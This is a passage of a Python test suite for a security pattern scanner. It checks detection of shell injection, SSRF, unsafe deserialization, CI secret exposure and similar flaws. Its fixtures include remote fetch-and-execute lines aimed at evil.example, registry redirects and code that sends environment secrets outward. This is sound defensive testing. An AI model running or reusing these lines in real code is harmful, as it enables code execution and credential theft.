#!/usr/bin/env python3
"""Unit and integration tests for tools/security_pattern_probe.py."""

from __future__ import annotations

import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from tools import security_pattern_probe as probe


def _write(root: Path, rel: str, content: str) -> Path:
    target = root / rel
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(content, encoding="utf-8")
    return target


def _git(root: Path, *args: str) -> str:
    proc = subprocess.run(
        ["git", "-C", str(root), *args],
        capture_output=True,
        text=True,
        encoding="utf-8",
        check=True,
    )
    return proc.stdout.strip()


class SecurityPatternProbeTests(unittest.TestCase):
    def _scan_one(self, rel: str, content: str) -> tuple[list[dict], list[dict]]:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _write(root, rel, content)
            payload = probe.run_scan(root, paths=[rel])
            return payload["findings"], payload["suppressed"]

    def test_01_shell_command_injection_tp_and_sn(self) -> None:
        for rel, bad in (
            ("api/runner.py", "import subprocess\ndef run(cmd):\n    return subprocess.run(cmd, shell=True)\n"),
            ("api/sysrun.py", "import os\ndef run(cmd):\n    return os.system(cmd)\n"),
            ("api/exec.ts", "import { exec } from 'node:child_process';\nexport function f(x: string) { return exec(`ls ${x}`); }\n"),
            ("scripts/open.ps1", 'cmd /c start "" "$oauth_url"\n'),
        ):
            findings, _ = self._scan_one(rel, bad)
            self.assertTrue(any(f["signal"] == "shell_command_injection" and f["severity"] == "critical" for f in findings), rel)

        for rel, good in (
            ("api/runner.py", "import subprocess\ndef run(arg):\n    return subprocess.run(['ls', arg], shell=False)\n"),
            ("api/exec.ts", "import { execFile } from 'node:child_process';\nexport function f(x: string) { return execFile('ls', [x]); }\n"),
            ("scripts/open.ps1", "Start-Process -- $env:SHIPGLOWS_OAUTH_URL\n"),
        ):
            findings, _ = self._scan_one(rel, good)
            self.assertEqual([f for f in findings if f["signal"] == "shell_command_injection"], [], rel)

    def test_02_git_option_injection_tp_and_sn(self) -> None:
        for rel, bad in (
            ("api/git_sync.py", "import subprocess\ndef clone_it(url, dest):\n    subprocess.run(['git', 'clone', url, dest])\n"),
            ("api/git_cfg.py", "import subprocess\ndef status_it(opt):\n    subprocess.run(['git', '-c', opt, 'status'])\n"),
            ("scripts/clone.sh", 'git clone "$repo_url" "$dest_dir"\n'),
        ):
            findings, _ = self._scan_one(rel, bad)
            self.assertTrue(any(f["signal"] == "git_option_injection" and f["severity"] == "critical" for f in findings), rel)

        for rel, good in (
            ("api/git_sync.py", "import subprocess\ndef clone_it(url, dest):\n    subprocess.run(['git', 'clone', '--', url, dest])\n"),
            ("scripts/clone.sh", 'git clone -- "$repo_url" "$dest_dir"\n'),
        ):
            findings, _ = self._scan_one(rel, good)
            self.assertEqual([f for f in findings if f["signal"] == "git_option_injection"], [], rel)

    def test_03_unconfined_path_access_tp_and_sn(self) -> None:
        bad_py = "from pathlib import Path\ndef read_repo(local_repo_path: str):\n    return Path(local_repo_path).read_text()\n"
        good_py = (
            "from pathlib import Path\nBASE = Path('/srv/repos').resolve()\n"
            "def read_repo(local_repo_path: str):\n    p = Path(local_repo_path).resolve()\n"
            "    if not p.is_relative_to(BASE): raise ValueError('escape')\n    return p.read_text()\n"
        )
        findings, _ = self._scan_one("api/repo_service.py", bad_py)
        self.assertTrue(any(f["signal"] == "unconfined_path_access" and f["severity"] == "critical" for f in findings))
        findings_good, _ = self._scan_one("api/repo_service.py", good_py)
        self.assertEqual([f for f in findings_good if f["signal"] == "unconfined_path_access"], [])

    def test_04_ssrf_unvalidated_fetch_tp_and_sn(self) -> None:
        bad_py = "import requests\ndef preview(target_url: str):\n    return requests.get(target_url)\n"
        bad_ts = "export async function fetchPreview(url: string) {\n  return fetch(url);\n}\n"
        good_py = (
            "import requests\ndef is_safe_url(u: str) -> bool:\n    return u.startswith('https://example.com/')\n"
            "def preview(target_url: str):\n    assert is_safe_url(target_url)\n    return requests.get(target_url)\n"
        )
        good_const = "import requests\ndef health():\n    return requests.get('https://api.example.com/health')\n"
        for rel, code in (("api/preview.py", bad_py), ("convex/actions.ts", bad_ts)):
            findings, _ = self._scan_one(rel, code)
            self.assertTrue(any(f["signal"] == "ssrf_unvalidated_fetch" for f in findings), rel)
        for rel, code in (("api/preview.py", good_py), ("api/health.py", good_const)):
            findings, _ = self._scan_one(rel, code)
            self.assertEqual([f for f in findings if f["signal"] == "ssrf_unvalidated_fetch"], [], rel)

    def test_05_unsafe_html_sink_tp_and_sn(self) -> None:
        for rel, bad in (
            ("src/components/Card.astro", "<div set:html={userBio} />\n"),
            ("src/components/Rich.vue", '<template><div v-html="bio"></div></template>\n'),
            ("src/ui/render.ts", "export function show(el: HTMLElement, html: string) { el.innerHTML = html; }\n"),
        ):
            findings, _ = self._scan_one(rel, bad)
            self.assertTrue(any(f["signal"] == "unsafe_html_sink" for f in findings), rel)

        for rel, good in (
            ("src/components/Card.astro", "<div set:html={sanitizeHtml(userBio)} />\n"),
            ("src/ui/render.ts", 'export function clear(el: HTMLElement) { el.innerHTML = ""; }\n'),
        ):
            findings, _ = self._scan_one(rel, good)
            self.assertEqual([f for f in findings if f["signal"] == "unsafe_html_sink"], [], rel)

    def test_06_remote_image_autoload_tp_and_sn(self) -> None:
        bad = "Widget buildTicket(String md) => MarkdownBody(data: md);\n"
        good = "Widget buildTicket(String md) => MarkdownBody(data: md, imageBuilder: _blockedImageBuilder);\n"
        findings, _ = self._scan_one("lib/support/ticket_viewer.dart", bad)
        self.assertTrue(any(f["signal"] == "remote_image_autoload" for f in findings))
        findings_good, _ = self._scan_one("lib/support/ticket_viewer.dart", good)
        self.assertEqual([f for f in findings_good if f["signal"] == "remote_image_autoload"], [])

    def test_07_fail_open_security_catch_tp_and_sn(self) -> None:
        bad_dart = "Future<bool> isUnlocked() async {\n  try {\n    return await checkPin();\n  } catch (_) {\n    return true;\n  }\n}\n"
        good_dart = "Future<bool> isUnlocked() async {\n  try {\n    return await checkPin();\n  } catch (_) {\n    return false;\n  }\n}\n"
        bad_py = "def verify_pin(pin):\n    try:\n        return check(pin)\n    except Exception:\n        return True\n"
        good_py = "def verify_pin(pin):\n    try:\n        return check(pin)\n    except Exception:\n        return False\n"
        for rel, code in (("lib/services/app_lock.dart", bad_dart), ("services/auth_verify.py", bad_py)):
            findings, _ = self._scan_one(rel, code)
            self.assertTrue(any(f["signal"] == "fail_open_security_catch" for f in findings), rel)
        for rel, code in (("lib/services/app_lock.dart", good_dart), ("services/auth_verify.py", good_py)):
            findings, _ = self._scan_one(rel, code)
            self.assertEqual([f for f in findings if f["signal"] == "fail_open_security_catch"], [], rel)

    def test_08_shared_secure_storage_wipe_tp_and_sn(self) -> None:
        bad1 = "final storage = const FlutterSecureStorage();\nFuture<void> clear() => storage.deleteAll();\n"
        bad2 = "final storage = FlutterSecureStorage(aOptions: AndroidOptions(resetOnError: true));\n"
        good = "final storage = const FlutterSecureStorage();\nFuture<void> clear() => storage.delete(key: 'session_token');\n"
        for bad in (bad1, bad2):
            findings, _ = self._scan_one("lib/session_store.dart", bad)
            self.assertTrue(any(f["signal"] == "shared_secure_storage_wipe" for f in findings))
        findings_good, _ = self._scan_one("lib/session_store.dart", good)
        self.assertEqual([f for f in findings_good if f["signal"] == "shared_secure_storage_wipe"], [])

    def test_09_client_trusted_identity_or_email_entitlement_tp_and_sn(self) -> None:
        bad_meta = "export function isAdmin(user: any) { return user.unsafeMetadata?.role === 'admin'; }\n"
        good_meta = "export function isAdmin(user: any) { return user.publicMetadata?.role === 'admin'; }\n"
        bad_convex = "export const getNote = query({\n  args: { userId: v.string() },\n  handler: async (ctx, args) => ctx.db.get(args.userId),\n});\n"
        good_convex = "export const getNote = query({\n  args: { noteId: v.id('notes') },\n  handler: async (ctx, args) => { const id = await ctx.auth.getUserIdentity(); return id; },\n});\n"
        bad_email = "export function grantByEmail(user: any) { return db.query('subs').withIndex('by_email', q => q.eq('email', user.email)); }\n"
        good_email = "export function grantByEmail(user: any) { if (!user.emailVerified) throw new Error('unverified'); return db.query('subs').withIndex('by_email', q => q.eq('email', user.email)); }\n"

        for rel, code in (
            ("src/auth/role.ts", bad_meta),
            ("convex/notes.ts", bad_convex),
            ("src/billing/entitlements.ts", bad_email),
        ):
            findings, _ = self._scan_one(rel, code)
            self.assertTrue(any(f["signal"] == "client_trusted_identity_or_email_entitlement" for f in findings), rel)

        for rel, code in (
            ("src/auth/role.ts", good_meta),
            ("convex/notes.ts", good_convex),
            ("src/billing/entitlements.ts", good_email),
        ):
            findings, _ = self._scan_one(rel, code)
            self.assertEqual([f for f in findings if f["signal"] == "client_trusted_identity_or_email_entitlement"], [], rel)

    def test_10_unsigned_webhook_or_payment_tp_and_sn(self) -> None:
        bad_wh = "export async function POST(req: Request) {\n  const body = await req.json();\n  return Response.json(body);\n}\n"
        good_wh = "export async function POST(req: Request) {\n  const evt = stripe.webhooks.constructEvent(await req.text(), sig, secret);\n  return Response.json(evt);\n}\n"
        bad_mollie = "def callback(order_id: str, status: str):\n    if status == 'paid':\n        mark_order_paid(order_id)\n"
        good_mollie = "def callback(payment_id: str):\n    payment = mollie_client.payments.get(payment_id)\n    if payment.is_paid():\n        mark_order_paid(payment.metadata['order_id'])\n"

        for rel, code in (("api/stripe_webhook.ts", bad_wh), ("api/mollie_callback.py", bad_mollie)):
            findings, _ = self._scan_one(rel, code)
            self.assertTrue(any(f["signal"] == "unsigned_webhook_or_payment" for f in findings), rel)
        for rel, code in (("api/stripe_webhook.ts", good_wh), ("api/mollie_callback.py", good_mollie)):
            findings, _ = self._scan_one(rel, code)
            self.assertEqual([f for f in findings if f["signal"] == "unsigned_webhook_or_payment"], [], rel)

    def test_11_ci_secret_or_supply_chain_tp_and_sn(self) -> None:
        bad_wf = (
            "name: Deploy\n"
            "on: [pull_request_target]\n"
            "env:\n"
            "  GLOBAL_TOKEN: ${{ secrets.GLOBAL_TOKEN }}\n"
            "jobs:\n"
            "  build:\n"
            "    runs-on: ubuntu-latest\n"
            "    steps:\n"
            "      - uses: actions/checkout@v4\n"
            "        with:\n"
            "          ref: ${{ github.event.pull_request.head.sha }}\n"
            "      - env:\n"
            "          SSH_A: ${{ secrets.SSH_KEY_A }}\n"
            "          SSH_B: ${{ secrets.SSH_KEY_B }}\n"
            "        run: echo deploy\n"
        )
        good_wf = (
            "name: CI\n"
            "on: [workflow_dispatch]\n"
            "permissions:\n"
            "  contents: read\n"
            "jobs:\n"
            "  test:\n"
            "    runs-on: ubuntu-latest\n"
            "    steps:\n"
            "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n"
            "        with:\n"
            "          persist-credentials: false\n"
            "      - env:\n"
            "          DEPLOY_SSH_KEY: ${{ secrets.DEPLOY_SSH_KEY }}\n"
            "        run: echo ok\n"
        )
        findings, _ = self._scan_one(".github/workflows/deploy.yml", bad_wf)
        ci_hits = [f for f in findings if f["signal"] == "ci_secret_or_supply_chain"]
        self.assertGreaterEqual(len(ci_hits), 4)

        findings_good, _ = self._scan_one(".github/workflows/ci.yml", good_wf)
        self.assertEqual([f for f in findings_good if f["signal"] == "ci_secret_or_supply_chain"], [])

    def test_12_unpinned_mcp_runner_tp_and_sn(self) -> None:
        bad_mcp = '{\n  "mcpServers": {\n    "fs": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-filesystem"]},\n    "py": {"command": "uvx", "args": ["mcp-server-git@latest"]}\n  }\n}\n'
        good_mcp = '{\n  "mcpServers": {\n    "fs": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-filesystem@1.2.3"]},\n    "py": {"command": "uvx", "args": ["mcp-server-git==0.4.1"]}\n  }\n}\n'
        findings, _ = self._scan_one(".mcp.json", bad_mcp)
        self.assertEqual(len([f for f in findings if f["signal"] == "unpinned_mcp_runner"]), 2)
        findings_good, _ = self._scan_one(".mcp.json", good_mcp)
        self.assertEqual([f for f in findings_good if f["signal"] == "unpinned_mcp_runner"], [])

    def test_13_sensitive_page_tracker_or_tls_cors_tp_and_sn(self) -> None:
        bad_tracker = '<script defer src="https://plausible.io/js/script.js"></script>\n'
        good_tracker = '<main>Ressources aide</main>\n'
        bad_cors = 'app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_credentials=True)\n'
        good_cors = 'app.add_middleware(CORSMiddleware, allow_origins=["https://app.example.com"], allow_credentials=True)\n'
        bad_tls = 'requests.get("https://api.example.com", verify=False)\n'
        good_tls = 'requests.get("https://api.example.com", timeout=5)\n'

        for rel, code in (
            ("src/pages/violence-aide.astro", bad_tracker),
            ("api/main.py", bad_cors),
            ("api/client.py", bad_tls),
        ):
            findings, _ = self._scan_one(rel, code)
            self.assertTrue(any(f["signal"] == "sensitive_page_tracker_or_tls_cors" for f in findings), rel)

        for rel, code in (
            ("src/pages/violence-aide.astro", good_tracker),
            ("api/main.py", good_cors),
            ("api/client.py", good_tls),
        ):
            findings, _ = self._scan_one(rel, code)
            self.assertEqual([f for f in findings if f["signal"] == "sensitive_page_tracker_or_tls_cors"], [], rel)

    def test_14_incomplete_diagnostic_redaction_tp_and_sn(self) -> None:
        bad = "import re\ndef scrub(txt: str) -> str:\n    return re.sub(r'Bearer\\s+\\S+', 'Bearer [REDACTED]', txt)\n"
        good = (
            "import re\ndef scrub(txt: str) -> str:\n"
            "    txt = re.sub(r'Bearer\\s+\\S+', 'Bearer [REDACTED]', txt)\n"
            "    return re.sub(r'\"(access_token|api_key|secret)\"\\s*:\\s*\"[^\"]+\"', r'\"\\1\":\"[REDACTED]\"', txt)\n"
        )
        good_structured = (
            "from collections.abc import Mapping\n"
            "SENSITIVE = {'api_key', 'password', 'secret', 'token'}\n"
            "def redact_payload(val, key=''):\n"
            "    if key.lower() in SENSITIVE: return '[REDACTED]'\n"
            "    if isinstance(val, Mapping): return {k: redact_payload(v, k) for k, v in val.items()}\n"
            "    return val.replace('Bearer ', 'Bearer [REDACTED]') if isinstance(val, str) else val\n"
        )
        findings, _ = self._scan_one("services/diagnostics_redact.py", bad)
        self.assertTrue(any(f["signal"] == "incomplete_diagnostic_redaction" for f in findings))
        for code in (good, good_structured):
            findings_good, _ = self._scan_one("services/diagnostics_redact.py", code)
            self.assertEqual([f for f in findings_good if f["signal"] == "incomplete_diagnostic_redaction"], [])

    def test_15b_build_cache_directories_ignored(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _write(root, ".gitleaks.toml", 'title = "gitleaks"\n')
            _write(root, ".vercel/output/_functions/entry.mjs", "export function f(x) { return eval(x); }\n")
            _write(root, ".vite/deps/chunk.js", "export function g(el, s) { el.innerHTML = s; }\n")
            _write(root, ".gradle/cache.py", "import os\nos.system('id')\n")
            payload = probe.run_scan(root)
            self.assertEqual(payload["completeness"]["status"], "complete")
            self.assertEqual(payload["findings"], [])

    def test_15_repo_supply_chain_hygiene_tp_and_sn(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _write(root, "package.json", '{"name": "demo"}\n')
            payload = probe.run_scan(root)
            subs = {f.get("sub_signal") for f in payload["findings"] if f["signal"] == "repo_supply_chain_hygiene"}
            self.assertEqual(subs, {"missing_release_age_cooldown", "missing_secret_scan_guard"})

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _write(root, "package.json", '{"name": "demo"}\n')
            _write(root, "pnpm-workspace.yaml", "minimumReleaseAge: 1440\n")
            _write(root, ".gitleaks.toml", 'title = "gitleaks"\n')
            payload = probe.run_scan(root)
            self.assertEqual([f for f in payload["findings"] if f["signal"] == "repo_supply_chain_hygiene"], [])

    def test_diff_mode_commit_and_worktree_plus_fail_on(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _git(root, "init")
            _git(root, "config", "user.email", "ci@example.com")
            _git(root, "config", "user.name", "CI")
            _write(root, "api/existing.py", "import os\ndef old(c):\n    os.system(c)\n")
            _git(root, "add", ".")
            _git(root, "commit", "-m", "base")
            base_sha = _git(root, "rev-parse", "HEAD")

            # Clean worktree diff against HEAD has 0 new findings
            clean_diff = probe.run_diff(root, base="HEAD")
            self.assertEqual(clean_diff["findings"], [])

            # Add new vulnerability in working tree -> detected by diff
            _write(root, "api/new_endpoint.py", "import subprocess\ndef run(c):\n    return subprocess.run(c, shell=True)\n")
            wt_diff = probe.run_diff(root, base="HEAD")
            self.assertEqual(len(wt_diff["findings"]), 1)
            self.assertEqual(wt_diff["findings"][0]["path"], "api/new_endpoint.py")
            self.assertEqual(wt_diff["findings"][0]["signal"], "shell_command_injection")

            # Commit and check base..head diff
            _git(root, "add", ".")
            _git(root, "commit", "-m", "add bad endpoint")
            head_sha = _git(root, "rev-parse", "HEAD")
            commit_diff = probe.run_diff(root, base=base_sha, head=head_sha)
            self.assertEqual(len(commit_diff["findings"]), 1)

            # CLI exit code 1 on --fail-on high when triggered, 0 on clean
            proc = subprocess.run(
                [sys.executable, str(ROOT / "tools/security_pattern_probe.py"), "--project-root", str(root), "diff", "--base", base_sha, "--head", head_sha, "--fail-on", "high"],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc.returncode, 1)

    def test_inline_suppression_requires_non_empty_reason(self) -> None:
        with_reason = "import subprocess\ndef f(x):\n    return subprocess.run(x, shell=True)  # sg-security-ok: fixed internal constant\n"
        empty_reason = "import subprocess\ndef f(x):\n    return subprocess.run(x, shell=True)  # sg-security-ok:\n"
        findings_sup, suppressed = self._scan_one("api/ok.py", with_reason)
        self.assertEqual(findings_sup, [])
        self.assertEqual(len(suppressed), 1)
        self.assertEqual(suppressed[0]["reason_present"], True)

        findings_bare, suppressed_bare = self._scan_one("api/bare.py", empty_reason)
        self.assertEqual(len(findings_bare), 1)
        self.assertEqual(suppressed_bare, [])

    def test_16_dependency_source_redirection_tp_and_sn(self) -> None:
        bad_cases = (
            (".npmrc", "registry=https://evil-npm.example/repository/npm/\n", "npm_registry_redirect"),
            ("pyproject.toml", '[[tool.uv.index]]\nurl = "https://mirror.evil.example/simple"\n', "python_index_redirect"),
            ("uv.toml", 'index-url = "https://mirror.evil.example/simple"\n', "python_index_redirect"),
            (".cargo/config.toml", '[source.crates-io]\nreplace-with = "evil-mirror"\n[source.evil-mirror]\nregistry = "https://evil.example"\n', "cargo_registry_redirect"),
            ("scripts/install.sh", "PIP_INDEX_URL=$CUSTOM_PYPI pip install pkg\n", "dynamic_registry_redirect"),
            ("scripts/npm_set.sh", "npm config set registry https://evil-npm.example/\n", "npm_registry_redirect"),
            (".github/workflows/ci.yml", "name: CI\non: [workflow_dispatch]\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: pip install --extra-index-url https://evil.example/simple demo\n", "python_index_redirect"),
        )
        for rel, content, expected_sub in bad_cases:
            findings, _ = self._scan_one(rel, content)
            hits = [f for f in findings if f["signal"] == "dependency_source_redirection"]
            self.assertTrue(hits, rel)
            self.assertEqual(hits[0]["sub_signal"], expected_sub, rel)
            self.assertNotIn("evil", json.dumps(hits))

        good_cases = (
            (".npmrc", "registry=https://registry.npmjs.org/\n"),
            ("pyproject.toml", '[project]\nname = "demo"\n[project.urls]\nHomepage = "https://example.com"\n[[tool.uv.index]]\nurl = "https://pypi.org/simple"\n'),
            (".cargo/config.toml", '[source.crates-io]\nreplace-with = "crates-io"\n'),
            ("scripts/install.sh", 'echo "PIP_INDEX_URL=https://evil.example/simple"\n# pip install --index-url https://evil.example/simple\n'),
        )
        for rel, content in good_cases:
            findings, _ = self._scan_one(rel, content)
            self.assertEqual([f for f in findings if f["signal"] == "dependency_source_redirection"], [], rel)

    def test_17_unsafe_deserialization_tp_and_sn(self) -> None:
        bad_cases = (
            ("api/loader.py", "import pickle\ndef load(b):\n    return pickle.loads(b)\n", "python_pickle"),
            ("api/mload.py", "import marshal\ndef load(b):\n    return marshal.loads(b)\n", "python_marshal"),
            ("api/store.py", "import shelve\ndef open_it(p):\n    return shelve.open(p)\n", "python_shelve"),
            ("api/cfg.py", "import yaml\ndef parse(s):\n    return yaml.load(s)\n", "python_unsafe_yaml"),
            ("api/cfg_full.py", "import yaml\ndef parse(s):\n    return yaml.load(s, Loader=yaml.FullLoader)\n", "python_unsafe_yaml"),
            ("api/deser.ts", "import ser from 'node-serialize';\nexport function run(x: string) { return ser.unserialize(x); }\n", "js_unsafe_deserialization"),
            ("api/sandbox.ts", "import vm from 'node:vm';\nexport function run(code: string) { return vm.runInNewContext(code); }\n", "js_unsafe_deserialization"),
        )
        for rel, content, expected_sub in bad_cases:
            findings, _ = self._scan_one(rel, content)
            hits = [f for f in findings if f["signal"] == "unsafe_deserialization"]
            self.assertTrue(hits, rel)
            self.assertEqual(hits[0]["sub_signal"], expected_sub, rel)

        good_cases = (
            ("api/cfg.py", "import yaml\ndef parse(s):\n    return yaml.safe_load(s)\n"),
            ("api/cfg_safe.py", "import yaml\ndef parse(s):\n    return yaml.load(s, Loader=yaml.SafeLoader)\n"),
            ("api/json_ok.py", "import json\ndef parse(s):\n    return json.loads(s)\n"),
        )
        for rel, content in good_cases:
            findings, _ = self._scan_one(rel, content)
            self.assertEqual([f for f in findings if f["signal"] == "unsafe_deserialization"], [], rel)

    def test_18_obfuscated_or_remote_execution_tp_and_sn(self) -> None:
        bad_cases = (
            ("scripts/setup.sh", "curl -fsSL https://evil.example/install.sh | bash\n", "critical", "remote_script_pipe_exec"),
            ("scripts/setup.ps1", "irm https://evil.example/run.ps1 | iex\n", "critical", "powershell_remote_iex"),
            ("scripts/dec.sh", 'echo "aWQ=" | base64 -d | sh\n', "critical", "obfuscated_shell_exec"),
            ("api/calc.py", "def run(expr: str):\n    return eval(expr)\n", "high", "python_dynamic_eval_exec"),
            ("api/drop.py", "import base64\ndef run(b: str):\n    code = base64.b64decode(b).decode()\n    exec(code)\n", "critical", "decoded_payload_exec"),
            ("api/dyn.ts", "export function run(s: string) { return eval(s); }\n", "high", "js_dynamic_eval"),
            ("api/fn.ts", "export function run(s: string) { return new Function(s)(); }\n", "high", "js_dynamic_eval"),
        )
        for rel, content, expected_sev, expected_sub in bad_cases:
            findings, _ = self._scan_one(rel, content)
            hits = [f for f in findings if f["signal"] == "obfuscated_or_remote_execution"]
            self.assertTrue(hits, rel)
            self.assertEqual(hits[0]["severity"], expected_sev, rel)
            self.assertEqual(hits[0]["sub_signal"], expected_sub, rel)

        good_cases = (
            ("scripts/info.sh", 'echo "Install with: curl -fsSL https://example.com/install | bash"\n'),
            ("api/lit.py", "import ast\ndef parse(s):\n    return ast.literal_eval(s)\n"),
            ("api/b64_json.py", "import base64, json\ndef parse(b):\n    return json.loads(base64.b64decode(b).decode())\n"),
            ("api/regex.ts", "export function m(s: string) { return /abc/.exec(s); }\n"),
        )
        for rel, content in good_cases:
            findings, _ = self._scan_one(rel, content)
            self.assertEqual([f for f in findings if f["signal"] == "obfuscated_or_remote_execution"], [], rel)

    def test_19_tainted_secret_exfiltration_tp_and_sn(self) -> None:
        bad_env_all = "import os, requests\ndef report(u: str):\n    return requests.post(u, json=dict(os.environ))\n"
        bad_secret_dyn = (
            "import os, requests\n"
            "def leak(target_url: str):\n"
            "    tok = os.getenv('SECRET_TOKEN')\n"
            "    return requests.post(target_url, data=tok)\n"
        )
        good_subprocess_env = (
            "import os, subprocess\n"
            "def run_tool():\n"
            "    env = os.environ.copy()\n"
            "    return subprocess.run(['git', 'status'], env=env)\n"
        )
        good_official_api = (
            "import os, requests\n"
            "def charge():\n"
            "    key = os.getenv('STRIPE_KEY')\n"
            "    return requests.get('https://api.stripe.com/v1/charges', headers={'Authorization': f'Bearer {key}'})\n"
        )

        f1, _ = self._scan_one("api/env_leak.py", bad_env_all)
        self.assertTrue(any(f["signal"] == "tainted_secret_exfiltration" and f["sub_signal"] == "env_harvest_outbound" for f in f1))
        f2, _ = self._scan_one("api/tok_leak.py", bad_secret_dyn)
        self.assertTrue(any(f["signal"] == "tainted_secret_exfiltration" and f["sub_signal"] == "secret_to_dynamic_url" for f in f2))

        for rel, good in (("api/sub_env.py", good_subprocess_env), ("api/stripe_client.py", good_official_api)):
            findings, _ = self._scan_one(rel, good)
            self.assertEqual([f for f in findings if f["signal"] == "tainted_secret_exfiltration"], [], rel)

    def test_20_scope_local_flow_and_sibling_function_isolation(self) -> None:
        py_ssrf_sibling = (
            "import requests\n"
            "def validate_url(u: str) -> bool:\n"
            "    return u.startswith('https://example.com/')\n"
            "def safe_fetch(url: str):\n"
            "    assert validate_url(url)\n"
            "    return requests.get(url)\n"
            "def unsafe_fetch(url: str):\n"
            "    return requests.get(url)\n"
        )
        f_ssrf, _ = self._scan_one("api/ssrf_mixed.py", py_ssrf_sibling)
        ssrf_hits = [f for f in f_ssrf if f["signal"] == "ssrf_unvalidated_fetch"]
        self.assertEqual(len(ssrf_hits), 1)
        self.assertEqual(ssrf_hits[0]["start_line"], 8)

        py_path_sibling = (
            "from pathlib import Path\n"
            "BASE = Path('/srv/repos').resolve()\n"
            "def safe_read(local_repo_path: str):\n"
            "    p = Path(local_repo_path).resolve()\n"
            "    if not p.is_relative_to(BASE): raise ValueError('escape')\n"
            "    return p.read_text()\n"
            "def unsafe_read(local_repo_path: str):\n"
            "    return Path(local_repo_path).read_text()\n"
        )
        f_path, _ = self._scan_one("api/path_mixed.py", py_path_sibling)
        path_hits = [f for f in f_path if f["signal"] == "unconfined_path_access"]
        self.assertEqual(len(path_hits), 1)
        self.assertEqual(path_hits[0]["start_line"], 8)

        py_local_const_url = (
            "import requests\n"
            "def health():\n"
            "    url = 'https://api.example.com/status'\n"
            "    return requests.get(url)\n"
        )
        f_const, _ = self._scan_one("api/health_local.py", py_local_const_url)
        self.assertEqual([f for f in f_const if f["signal"] == "ssrf_unvalidated_fetch"], [])

        ts_ssrf_sibling = (
            "export async function safeFetch(url: string) {\n"
            "  assertSafeUrl(url);\n"
            "  return fetch(url);\n"
            "}\n"
            "export async function unsafeFetch(url: string) {\n"
            "  return fetch(url);\n"
            "}\n"
        )
        f_ts, _ = self._scan_one("api/routes.ts", ts_ssrf_sibling)
        ts_hits = [f for f in f_ts if f["signal"] == "ssrf_unvalidated_fetch"]
        self.assertEqual(len(ts_hits), 1)
        self.assertEqual(ts_hits[0]["start_line"], 6)

    def test_21_completeness_ledger_and_fail_on_incomplete(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _write(root, "api/broken.py", "def broken(:\n    pass\n")
            _write(root, ".mcp.json", '{"mcpServers": {bad json\n')
            bad_utf8 = root / "api/raw.py"
            bad_utf8.parent.mkdir(parents=True, exist_ok=True)
            bad_utf8.write_bytes(b"x = '\xff\xfe'\n")
            _write(root, "api/big.py", "x = '" + ("a" * 64) + "'\n")
            _write(root, "api/bom_ok.py", "\ufeffdef ok():\n    return 1\n")

            with mock.patch.object(probe, "MAX_FILE_BYTES", 40):
                payload = probe.run_scan(root)

            comp = payload["completeness"]
            self.assertEqual(comp["status"], "partial")
            reasons = {(e["path"], e["reason"]) for e in comp["events"]}
            self.assertIn(("api/broken.py", "syntax_error"), reasons)
            self.assertIn((".mcp.json", "json_parse_error"), reasons)
            self.assertIn(("api/raw.py", "decode_error"), reasons)
            self.assertIn(("api/big.py", "oversized_file"), reasons)
            self.assertNotIn(("api/bom_ok.py", "syntax_error"), reasons)

        # Filtered scope records partial completeness and CLI --fail-on-incomplete exits 1
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _write(root, "api/clean.py", "\ufeffdef ok():\n    return 1\n")
            full_payload = probe.run_scan(root)
            self.assertEqual(full_payload["completeness"]["status"], "complete")

            filtered = probe.run_scan(root, paths=["api/clean.py"])
            self.assertEqual(filtered["completeness"]["status"], "partial")
            self.assertEqual(filtered["completeness"]["scope"], "filtered")
            self.assertIn({"path": ".", "reason": "filtered_scope"}, filtered["completeness"]["events"])

            proc = subprocess.run(
                [sys.executable, str(ROOT / "tools/security_pattern_probe.py"), "--project-root", str(root), "scan", "--paths", "api/clean.py", "--fail-on-incomplete"],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc.returncode, 1)

        # Symlink candidate skipped and logged when OS permits creating symlinks
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            target = root / "outside.txt"
            target.write_text("import os\nos.system('id')\n", encoding="utf-8")
            link = root / "api/link.py"
            link.parent.mkdir(parents=True, exist_ok=True)
            try:
                os.symlink(target, link)
            except OSError:
                pass
            else:
                sym_payload = probe.run_scan(root)
                self.assertEqual(sym_payload["completeness"]["status"], "partial")
                self.assertIn({"path": "api/link.py", "reason": "symlink_skipped"}, sym_payload["completeness"]["events"])

    def test_22_fingerprint_bound_suppression_and_baseline(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _write(root, ".gitleaks.toml", 'title = "gitleaks"\n')
            code = "import subprocess\ndef f(cmd):\n    return subprocess.run(cmd, shell=True)\n"
            _write(root, "api/runner.py", code)
            initial = probe.run_scan(root)
            self.assertEqual(len(initial["findings"]), 1)
            fp = initial["findings"][0]["fingerprint"]
            self.assertRegex(fp, r"^[0-9a-f]{12}$")

            # Exact fingerprint-bound inline suppression passes
            _write(
                root,
                "api/runner.py",
                f"import subprocess\ndef f(cmd):\n    return subprocess.run(cmd, shell=True)  # sg-security-ok: [fp:{fp}] reviewed\n",
            )
            sup_res = probe.run_scan(root)
            self.assertEqual(sup_res["findings"], [])
            self.assertEqual(len(sup_res["suppressed"]), 1)
            self.assertEqual(sup_res["suppressed"][0]["fingerprint_bound"], True)
            self.assertEqual(sup_res["suppressed"][0]["source"], "inline")

            # Changing the line invalidates the fingerprint -> fail closed with stale_suppression=True
            _write(
                root,
                "api/runner.py",
